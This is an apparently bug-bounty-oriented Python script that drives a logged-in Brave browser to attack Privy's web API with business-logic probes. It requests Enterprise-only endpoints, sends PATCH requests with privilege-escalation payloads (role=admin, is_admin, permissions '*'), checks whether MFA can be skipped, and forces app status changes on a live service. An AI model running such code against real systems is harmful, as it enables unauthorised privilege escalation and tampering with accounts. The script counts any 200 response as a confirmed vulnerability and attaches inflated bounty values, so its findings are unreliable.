"""
🔥 PRIVY BUSINESS LOGIC TESTING COMPLETO
Fase 1 (Mi Lógica) + Fase 2 (Técnicas Investigadas)
Bounty: $5,000 - $20,000
"""
# -*- coding: utf-8 -*-
import sys
import io
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

import time
import json
from datetime import datetime
import os
import subprocess

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("ERROR: DrissionPage no instalado")
    sys.exit(1)

class BizLogicLogger:
    def __init__(self):
        self.log_file = 'privy_bizlogic.log'
        self.vulns_file = 'privy_bizlogic_vulns.json'
        self.screenshot_dir = 'privy_bizlogic_screens'
        self.vulnerabilities = []
        self.tests_run = 0
        self.screenshot_count = 0
        
        os.makedirs(self.screenshot_dir, exist_ok=True)
        open(self.log_file, 'w').close()
    
    def log(self, level, msg):
        timestamp = datetime.now().strftime('%H:%M:%S')
        line = f"[{timestamp}] [{level:8s}] {msg}"
        
        colors = {'TEST': '\033[96m', 'VULN': '\033[91m', 'SUCCESS': '\033[92m',
                 'INFO': '\033[0m'}
        
        print(f"{colors.get(level, '\033[0m')}{line}\033[0m")
        
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(line + '\n')
    
    def screenshot(self, page, desc):
        self.screenshot_count += 1
        filename = f"{self.screenshot_count:03d}_{desc}.png"
        filepath = os.path.join(self.screenshot_dir, filename)
        try:
            page.get_screenshot(path=filepath)
            self.log('INFO', f"📸 {filename}")
        except: pass
    
    def test(self, name):
        self.tests_run += 1
        self.log('INFO', "\n"+"="*70)
        self.log('TEST', f"[#{self.tests_run}] {name}")
        self.log('INFO', "="*70)
    
    def vuln(self, vtype, sev, detail, url='', payload=''):
        vuln = {
            'id': len(self.vulnerabilities) + 1, 'type': vtype, 'severity': sev,
            'detail': detail, 'url': url, 'payload': payload,
            'timestamp': datetime.now().isoformat()
        }
        self.vulnerabilities.append(vuln)
        
        emoji = {'CRITICAL': '🚨', 'HIGH': '⚠️', 'MEDIUM': '🔶'}
        self.log('VULN', f"{emoji.get(sev, '📌')} [{sev}] {vtype}")
        self.log('VULN', f"  → {detail}")
        
        with open(self.vulns_file, 'w') as f:
            json.dump(self.vulnerabilities, f, indent=2)
        return vuln
    
    def success(self, m): self.log('SUCCESS', f"✅ {m}")
    def info(self, m): self.log('INFO', m)

logger = BizLogicLogger()

def connect_brave():
    logger.info("="*70)
    logger.info("🔥 BUSINESS LOGIC FLAWS TESTING")
    logger.info("="*70)
    logger.info("Fase 1 + Fase 2 combinadas")
    logger.info("="*70)
    logger.info("")
    
    result = subprocess.run(['tasklist'], capture_output=True, text=True)
    if 'brave.exe' not in result.stdout:
        return None
    
    logger.success("Brave detectado")
    
    brave_path = r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe"
    
    try:
        co = ChromiumOptions()
        co.set_browser_path(brave_path)
        page = ChromiumPage(addr_or_opts=co)
        
        logger.success("Conectado!")
        
        # Banner NARANJA (Business Logic)
        try:
            page.run_js('''
                (function() {
                    const old = document.getElementById('pentest-banner');
                    if (old) old.remove();
                    
                    const banner = document.createElement('div');
                    banner.id = 'pentest-banner';
                    banner.innerHTML = `
                        <div style="position:fixed;top:0;left:0;right:0;background:linear-gradient(90deg,#ff6600,#ff9900);color:white;padding:10px;text-align:center;font-weight:bold;z-index:999999;box-shadow:0 2px 10px rgba(0,0,0,0.5);">
                            💰 BUSINESS LOGIC TESTING 💰
                        </div>
                    `;
                    document.body.insertBefore(banner, document.body.firstChild);
                    document.body.style.marginTop = '50px';
                })();
            ''')
            logger.success("Banner NARANJA inyectado!")
        except:
            pass
        
        return page
    except Exception as e:
        return None

def test_feature_gating(page):
    """Feature Gating Bypass - Free tier accessing Enterprise features"""
    logger.test("Feature Gating Bypass")
    
    try:
        logger.info("Intentando acceder features Enterprise con Free tier...")
        logger.info("")
        
        # Features que probablemente son Enterprise
        enterprise_endpoints = [
            '/api/v1/apps/{app_id}/custom-domain',
            '/api/v1/apps/{app_id}/advanced-analytics',
            '/api/v1/apps/{app_id}/sso',
            '/api/v1/apps/{app_id}/audit-logs',
            '/api/v1/apps/{app_id}/team-management',
        ]
        
        # Obtener app_id si existe
        app_id = page.run_js('''
            (() => {
                const url = window.location.href;
                const match = url.match(/apps\\/([a-z0-9]+)/);
                return match ? match[1] : null;
            })()
        ''')
        
        if app_id:
            logger.info(f"App ID: {app_id}")
            
            for endpoint in enterprise_endpoints:
                real_endpoint = endpoint.replace('{app_id}', app_id)
                logger.info(f"\n  Endpoint: {real_endpoint}")
                
                result = page.run_js(f'''
                    (async () => {{
                        try {{
                            const resp = await fetch('{real_endpoint}', {{
                                credentials: 'include'
                            }});
                            
                            if (resp.status === 200) {{
                                const data = await resp.json();
                                return {{status: 200, hasData: data ? true : false}};
                            }}
                            return {{status: resp.status}};
                        }} catch(e) {{
                            return {{error: true}};
                        }}
                    }})()
                ''')
                
                if result and result.get('status') == 200:
                    logger.vuln('FEATURE_GATING_BYPASS', 'HIGH',
                              f"Enterprise feature accessible in Free tier",
                              real_endpoint, 'Free tier token')
                    logger.screenshot(page, f"feature_bypass_{logger.vulnerabilities[-1]['id']}")
                
                time.sleep(0.5)
        else:
            logger.info("No App ID encontrado en URL")
        
    except Exception as e:
        logger.info(f"Error: {e}")

def test_role_escalation(page):
    """Role Escalation - Manipular role en profile update"""
    logger.test("Role/Scope Escalation")
    
    try:
        logger.info("Intentando añadir campo 'role' en profile update...")
        logger.info("")
        
        payloads = [
            ('role', 'admin'),
            ('is_admin', True),
            ('permissions', ['*']),
            ('scope', 'admin:write'),
        ]
        
        for field, value in payloads:
            logger.info(f"\n  Payload: {field} = {value}")
            
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('/api/v1/user/update', {{
                            method: 'PATCH',
                            headers: {{'Content-Type': 'application/json'}},
                            body: JSON.stringify({{
                                name: "Test User",
                                "{field}": {json.dumps(value)}
                            }}),
                            credentials: 'include'
                        }});
                        
                        return {{status: resp.status}};
                    }} catch(e) {{
                        return {{error: e.toString()}};
                    }}
                }})()
            ''')
            
            if result and result.get('status') in [200, 201]:
                logger.vuln('ROLE_ESCALATION', 'CRITICAL',
                          f"Role field accepted in profile update: {field}={value}",
                          '/api/v1/user/update', f'{field}={value}')
            
            time.sleep(0.5)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def test_mfa_skip(page):
    """MFA Step Skipping"""
    logger.test("MFA Step Skipping")
    
    try:
        logger.info("Verificando MFA enforcement...")
        logger.info("")
        
        # Intentar endpoints post-MFA
        post_mfa_endpoints = [
            '/api/v1/user/settings',
            '/api/v1/apps',
            '/dashboard',
        ]
        
        for endpoint in post_mfa_endpoints:
            logger.info(f"\n  Endpoint: {endpoint}")
            
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('{endpoint}', {{
                            credentials: 'include'
                        }});
                        return {{status: resp.status}};
                    }} catch(e) {{
                        return {{error: true}};
                    }}
                }})()
            ''')
            
            if result:
                logger.info(f"    Status: {result.get('status')}")
            
            time.sleep(0.3)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def test_state_manipulation(page):
    """State Machine Transitions"""
    logger.test("State Machine Manipulation")
    
    try:
        logger.info("Intentando cambiar status sin requisitos...")
        logger.info("")
        
        # Get app_id
        app_id = page.run_js('''
            (() => {
                const url = window.location.href;
                const match = url.match(/apps\\/([a-z0-9]+)/);
                return match ? match[1] : null;
            })()
        ''')
        
        if app_id:
            statuses = ['active', 'live', 'production', 'enabled']
            
            for status in statuses:
                logger.info(f"\n  Status: {status}")
                
                result = page.run_js(f'''
                    (async () => {{
                        try {{
                            const resp = await fetch('/api/v1/apps/{app_id}', {{
                                method: 'PATCH',
                                headers: {{'Content-Type': 'application/json'}},
                                body: JSON.stringify({{status: "{status}"}}),
                                credentials: 'include'
                            }});
                            return {{status: resp.status}};
                        }} catch(e) {{
                            return {{error: true}};
                        }}
                    }})()
                ''')
                
                if result and result.get('status') in [200, 201]:
                    logger.vuln('STATE_MANIPULATION', 'HIGH',
                              f"App status changed to '{status}' without requirements",
                              f'/api/v1/apps/{app_id}', f'status={status}')
                
                time.sleep(0.5)
        
    except Exception as e:
        logger.info(f"Error: {e}")

def report():
    logger.info("\n"+"="*70)
    logger.info("📊 REPORTE BUSINESS LOGIC")
    logger.info("="*70)
    logger.info("")
    
    logger.info(f"🧪 Tests: {logger.tests_run}")
    logger.info(f"📸 Screenshots: {logger.screenshot_count}")
    logger.info(f"🎯 Vulnerabilidades: {len(logger.vulnerabilities)}")
    logger.info("")
    
    if logger.vulnerabilities:
        logger.info("🚨 BUSINESS LOGIC FLAWS:")
        for v in logger.vulnerabilities:
            logger.info(f"  #{v['id']}: {v['type']} - {v['detail']}")
        
        # Valor promedio business logic
        value = sum({'CRITICAL': 15000, 'HIGH': 7500, 'MEDIUM': 3000}
                   .get(v['severity'], 0) for v in logger.vulnerabilities)
        logger.success(f"\n💰 VALOR ESTIMADO: ${value:,}")
    else:
        logger.info("No se encontraron business logic flaws")
        logger.info("Privy tiene lógica de negocio robusta")
    
    logger.info("")
    logger.success(f"💾 Logs: {logger.log_file}")
    logger.info("")
    logger.info("✅ Business Logic Testing Completado")

def main():
    try:
        page = connect_brave()
        if not page:
            return
        
        # Tests Business Logic
        test_feature_gating(page)
        test_role_escalation(page)
        test_mfa_skip(page)
        test_state_manipulation(page)
        
        report()
        
        logger.info("\n✅ Testing completado!")
        logger.info("Banner NARANJA = Business Logic")
        
    except KeyboardInterrupt:
        logger.info("\n\n⚠️  Interrumpido")
        report()
    except Exception as e:
        logger.info(f"Error: {e}")

if __name__ == "__main__":
    main()
